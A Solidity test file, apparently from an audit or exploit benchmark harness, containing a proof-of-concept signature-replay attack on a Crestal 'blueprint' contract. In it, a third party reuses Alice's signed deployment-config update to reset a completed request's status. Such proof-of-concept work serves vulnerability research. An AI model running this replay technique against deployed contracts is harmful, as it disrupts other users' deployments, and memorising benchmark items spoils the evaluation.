// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L04_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    address private constant BOB = address(0xB0B);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createAgentForAlice() private returns (bytes32 requestID) {
        address alice = vm.addr(ALICE_PK);
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );
    }

    function _signUpdate(bytes32 projectId_, string memory config) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId_, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _status(bytes32 requestID) private view returns (uint8) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (uint8 st, ) = abi.decode(data, (uint8, address));
        return st;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();
        bytes32 requestID = _createAgentForAlice();

        string memory oldConfig = "oldConfig";
        bytes memory sig = _signUpdate(projectId, oldConfig);

        address alice = vm.addr(ALICE_PK);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, oldConfig, sig
        );

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");
        assertEq(_status(requestID), 5, "not GeneratedProof");

        vm.prank(BOB);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, oldConfig, sig
        );
        assertEq(_status(requestID), 2, "replay did not reset status");
    }
}
